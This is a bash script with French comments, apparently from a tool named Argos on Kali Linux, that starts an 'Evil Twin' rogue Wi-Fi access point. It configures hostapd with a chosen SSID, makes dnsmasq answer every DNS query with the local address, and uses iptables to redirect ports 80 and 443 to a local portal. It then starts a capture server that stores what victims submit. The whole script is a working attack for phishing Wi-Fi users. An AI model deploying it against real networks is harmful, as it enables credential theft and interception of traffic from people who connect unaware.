#!/bin/bash

# Arguments
SSID="${1:-Test-Evil-Twin}"
CHANNEL="${2:-6}"
TEMPLATE="${3:-}"

echo "=== Démarrage Evil Twin Argos ==="
echo "SSID: $SSID"
echo "Canal: $CHANNEL"
echo "Template: $TEMPLATE"

# Arrêter les processus existants sur wlan1
echo "Arrêt des processus existants..."
sudo pkill -f "hostapd.*wlan1" 2>/dev/null
sudo pkill -f "dnsmasq.*wlan1" 2>/dev/null
sudo pkill -f "capture_server.py" 2>/dev/null
sleep 1

# Configurer wlan1
echo "Configuration de wlan1..."
sudo ip link set wlan1 down
sudo ip addr flush dev wlan1
sudo ip link set wlan1 up
sudo iw dev wlan1 set type __ap
sudo ip addr add 192.168.100.1/24 dev wlan1

# Créer config hostapd
echo "Création config hostapd..."
cat > /tmp/evil.conf <<EOF
interface=wlan1
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CHANNEL
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF

# Créer config dnsmasq
echo "Création config dnsmasq..."
cat > /tmp/dnsmasq_evil.conf <<EOF
interface=wlan1
bind-interfaces
listen-address=192.168.100.1
dhcp-range=192.168.100.10,192.168.100.250,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
address=/#/192.168.100.1
log-dhcp
log-queries
EOF

# Configurer iptables pour rediriger vers le portail
echo "Configuration iptables..."
sudo iptables -t nat -F PREROUTING 2>/dev/null
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 80 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 443 -j DNAT --to-destination 192.168.100.1:80

# Démarrer dnsmasq
echo "Démarrage dnsmasq..."
sudo dnsmasq -C /tmp/dnsmasq_evil.conf -x /tmp/dnsmasq_evil.pid

# Démarrer hostapd
echo "Démarrage hostapd..."
sudo hostapd /tmp/evil.conf -B -P /tmp/hostapd_evil.pid

# Démarrer le serveur de capture
echo "Démarrage du serveur de capture..."
if [ -n "$TEMPLATE" ]; then
    export TEMPLATE_FILE="$TEMPLATE"
fi

cd /home/kali/argos
sudo -E python3 capture_server.py > /home/kali/argos/logs/server.log 2>&1 &

echo "=== Evil Twin démarré avec succès ==="
echo "SSID: $SSID"
echo "Canal: $CHANNEL"
echo "IP: 192.168.100.1"
echo "Captures dans: /home/kali/argos/captures/"
echo ""
echo "Pour arrêter: sudo pkill -f hostapd; sudo pkill -f dnsmasq; sudo pkill -f capture_server"